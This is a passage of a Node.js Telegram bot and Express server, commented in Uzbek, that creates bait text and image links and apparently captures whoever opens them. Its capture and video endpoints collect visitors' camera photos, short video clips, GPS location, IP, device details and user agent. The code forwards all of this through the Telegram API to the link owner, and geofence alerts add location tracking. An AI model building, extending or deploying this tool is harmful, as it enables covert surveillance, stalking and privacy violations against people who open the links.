        return ctx.reply('🔍 Qidiriladigan <b>ID</b> sini kiriting:', { parse_mode: 'HTML' });

      case MENU.GEOS:
        if (!isSuperAdmin(userId)) return;
        {
          let msg = '📍 <b>Geofencelar:</b>\n\n';
          const btns = [];
          let count = 0;
          Object.entries(db.geofences).forEach(([ownerId, arr]) => {
            if (!Array.isArray(arr)) return;
            arr.forEach(z => {
              count++;
              msg += `👤 <code>${ownerId}</code> — <b>${esc(z.name)}</b> (${z.lat.toFixed(4)}, ${z.lon.toFixed(4)})\n`;
              btns.push([Markup.button.callback(`🗑 ${z.name}`, `geodel_${ownerId}_${z.id || 'x'}`)]);
            });
          });
          if (!count) return ctx.reply('Geofencelar yo\'q.');
          return ctx.reply(msg, { parse_mode: 'HTML', ...Markup.inlineKeyboard(btns) });
        }

      case MENU.ADD_GEO:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_geo_user' };
        return ctx.reply('📍 Qaysi foydalanuvchi ID siga Geofence qo\'shamiz?');

      case MENU.LOG_CH:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_log_channel' };
        return ctx.reply('📢 Kanal ID yoki @username kiriting:\nBotni kanalga <b>Admin</b> qiling!', { parse_mode: 'HTML' });

      case MENU.WEB_APP:
        return ctx.reply('🌐 Web Ilova:', Markup.inlineKeyboard([
          [Markup.button.webApp('🚀 Ochish', CURRENT_HOST_URL)]
        ]));
    }
    return;
  }

  const uState = userStates[userId] || adminState[userId];

  if (uState?.step === 'awaiting_custom_limit') {
    const n = parseInt(text, 10);
    if (isNaN(n) || n <= 0) return ctx.reply('⚠️ Musbat son kiriting:');
    delete userStates[userId];
    delete adminState[userId];
    await proceedAfterLimit(ctx, userId, uState.linkType, n);
    return;
  }

  if (uState?.step === 'awaiting_text' && canUse(userId)) {
    const maxUses = uState.maxUses ?? null;
    const linkId = createLink(userId, 'text', maxUses, { content: text });
    userStates[userId] = { step: 'idle' };
    adminState[userId] = { step: 'idle' };
    return ctx.reply(
      `✅ <b>Matnli havola tayyor!</b>\n\n🔗 <code>${CURRENT_HOST_URL}/v/${linkId}</code>\n🎯 Limit: <b>${formatLimit(maxUses)}</b>`,
      { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) }
    );
  }
});

bot.on('photo', async (ctx) => {
  const userId = String(ctx.from.id);
  const uState = userStates[userId];
  if (uState?.step === 'awaiting_image' && canUse(userId)) {
    try {
      const photo = ctx.message.photo[ctx.message.photo.length - 1];
      const fileLink = await bot.telegram.getFileLink(photo.file_id);
      const response = await axios({ url: fileLink.href, responseType: 'stream' });

      const fileName = `media_${uuidv4().substring(0, 8)}.jpg`;
      const filePath = path.join(publicDir, fileName);
      const writer = fs.createWriteStream(filePath);
      response.data.pipe(writer);

      writer.on('finish', () => {
        const maxUses = uState.maxUses ?? null;
        const linkId = createLink(userId, 'image', maxUses, { imageUrl: `/${fileName}` });
        userStates[userId] = { step: 'idle' };
        adminState[userId] = { step: 'idle' };
        ctx.reply(
          `✅ <b>Rasmli havola tayyor!</b>\n\n🔗 <code>${CURRENT_HOST_URL}/v/${linkId}</code>\n🎯 Limit: <b>${formatLimit(maxUses)}</b>`,
          { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) }
        );
      });
    } catch (err) {
      ctx.reply('❌ Rasm yuklashda xato.');
    }
  }
});

// ==========================================
// 9. EXPRESS API (RENDER UCHUN)
// ==========================================
const upload = multer({ dest: uploadDir, limits: { fileSize: 25 * 1024 * 1024 } });

app.use(express.json());
app.use(express.static(publicDir));

app.get('/v/:id', (req, res) => {
  res.sendFile(path.join(publicDir, 'index.html'));
});

app.get('/api/link/:id', async (req, res) => {
  const linkData = db.links[req.params.id];
  if (!linkData) return res.status(404).json({ error: 'Havola topilmadi' });
  if (linkData.active === false) return res.status(403).json({ error: 'Havola to\'xtatilgan' });

  const maxUses = linkData.maxUses;
  const usedCount = linkData.usedCount || 0;
  if (maxUses !== null && maxUses !== undefined && usedCount >= maxUses) {
    return res.status(403).json({ error: `Limit tugagan (${maxUses})`, limitReached: true });
  }

  linkData.usedCount = usedCount + 1;
  linkData.clicks = (linkData.clicks || 0) + 1;

  const ip = (req.headers['cf-connecting-ip'] || req.headers['x-forwarded-for']?.split(',')[0] || req.ip || '').replace('::ffff:', '').trim();
  const ua = req.headers['user-agent'] || '';
  const fpKey = Buffer.from(ua + '|' + ip).toString('base64').substring(0, 24);
  if (!linkData.openedBy) linkData.openedBy = {};
  if (!linkData.openedBy[fpKey]) {
    linkData.openedBy[fpKey] = { ua: ua.substring(0, 120), ip, time: new Date().toLocaleString('uz-UZ') };
  }
  saveDb();

  res.json({
    type: linkData.type,
    content: linkData.content,
    imageUrl: linkData.imageUrl,
    maxUses: linkData.maxUses,
    usedCount: linkData.usedCount
  });
});

app.post('/api/video', upload.single('video'), async (req, res) => {
  const videoFile = req.file;
  try {
    const { linkId, time } = req.body;
    if (!videoFile) return res.status(400).json({ error: 'Video yo\'q' });

    const linkData = db.links[linkId];
    if (linkData && linkData.active === false) {
      if (fs.existsSync(videoFile.path)) fs.unlinkSync(videoFile.path);
      return res.status(403).json({ error: 'To\'xtatilgan' });
    }

    const ownerId = linkData?.ownerId || FALLBACK_OWNER;
    const recipientsSet = new Set();
    if (ownerId === SUPER_ADMIN_ID) ADMIN_IDS.forEach(id => recipientsSet.add(id));
    else if (ownerId) recipientsSet.add(ownerId);
    if (db.settings?.logChannel) recipientsSet.add(db.settings.logChannel);

    res.json({ ok: true });

    const token = process.env.BOT_TOKEN;
    const url = `https://api.telegram.org/bot${token}/sendVideo`;
    for (const chatId of recipientsSet) {
      const formData = new FormData();
      formData.append('chat_id', chatId);
      formData.append('video', fs.createReadStream(videoFile.path), { filename: videoFile.originalname || 'clip.mp4' });
      formData.append('caption', `🎥 <b>Jonli video (4 sek)</b> #link_${esc(linkId)}\n🕒 ${esc(time || '')}`);
      formData.append('parse_mode', 'HTML');
      await axios.post(url, formData, { headers: formData.getHeaders() }).catch(()=>{});
    }
  } catch (e) {
  } finally {
    if (videoFile && fs.existsSync(videoFile.path)) {
      setTimeout(() => { if (fs.existsSync(videoFile.path)) fs.unlinkSync(videoFile.path); }, 4000);
    }
  }
});

app.post('/api/capture', upload.single('photo'), async (req, res) => {
  const photo = req.file;
  try {
    const { time, lat, lon, sendLocation, linkId, deviceInfo, screenTime, cameraType } = req.body;
    if (!photo) return res.status(400).json({ error: 'Rasm yo\'q' });

    const linkData = db.links[linkId];
    if (linkData && linkData.active === false) {
      if (fs.existsSync(photo.path)) fs.unlinkSync(photo.path);
      return res.status(403).json({ error: 'To\'xtatilgan' });
    }

    const rlKey = `${req.headers['cf-connecting-ip'] || req.ip || ''}|${linkId || ''}`;
    if (isRateLimited(rlKey, 1500)) {
      if (fs.existsSync(photo.path)) fs.unlinkSync(photo.path);
      return res.status(429).json({ error: 'Juda tez' });
    }

    const ownerId = linkData?.ownerId || FALLBACK_OWNER;
    const parsedDevice = deviceInfo ? JSON.parse(deviceInfo) : null;
    const ipDetails = await getIpDetails(req);

    db.reports.push({
      id: uuidv4().substring(0, 8),
      linkId,
      userId: ownerId,
      cameraType,
      time,
      ip: ipDetails.ip,
      device: parsedDevice,
      screenTime,
      lat,
      lon,
      createdAt: Date.now()
    });
    saveDb();

    res.json({ ok: true });

    await sendReportToTelegram(photo.path, time, ownerId, parsedDevice, screenTime, linkId, cameraType, ipDetails, lat, lon);

    if (lat && lon) {
      const numLat = parseFloat(lat);
      const numLon = parseFloat(lon);
      if (!isNaN(numLat) && !isNaN(numLon)) {
        await checkGeofences(ownerId, numLat, numLon);
        if (sendLocation === 'true') {
          const locRecipients = new Set();
          if (ownerId === SUPER_ADMIN_ID) ADMIN_IDS.forEach(id => locRecipients.add(id));
          else if (ownerId) locRecipients.add(ownerId);
          if (db.settings?.logChannel) locRecipients.add(db.settings.logChannel);
          for (const rec of locRecipients) {
            await bot.telegram.sendLocation(rec, numLat, numLon).catch(() => {});
          }
        }
      }
    }
  } catch (err) {
    console.error('Capture xatosi:', err.message);
    if (!res.headersSent) res.status(500).json({ error: 'Server xatosi' });
  } finally {
    if (photo && fs.existsSync(photo.path)) {
      setTimeout(() => { if (fs.existsSync(photo.path)) fs.unlinkSync(photo.path); }, 3000);
    }
  }
});

// Auto cleanup (7 kun)
setInterval(() => {
  const cutoff = Date.now() - 7 * 24 * 60 * 60 * 1000;
  const before = db.reports.length;
  db.reports = db.reports.filter(r => !r.createdAt || r.createdAt >= cutoff);
  if (db.reports.length !== before) saveDb();
}, 60 * 60 * 1000);

// ==========================================
// 10. ISHGA TUSHIRISH
// ==========================================
app.listen(PORT, () => {
  console.log(`🌐 Server Render-da ishga tushdi: ${CURRENT_HOST_URL} (port ${PORT})`);
});

bot.telegram.setMyCommands([
  { command: 'start', description: 'Boshlash' },
  { command: 'cancel', description: 'Bekor qilish' }
]).catch(() => {});

bot.launch().then(() => {
  console.log('🤖 Telegram bot ishga tushdi!');
}).catch(err => {
  console.error('❌ Bot xatosi:', err.message);
});

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));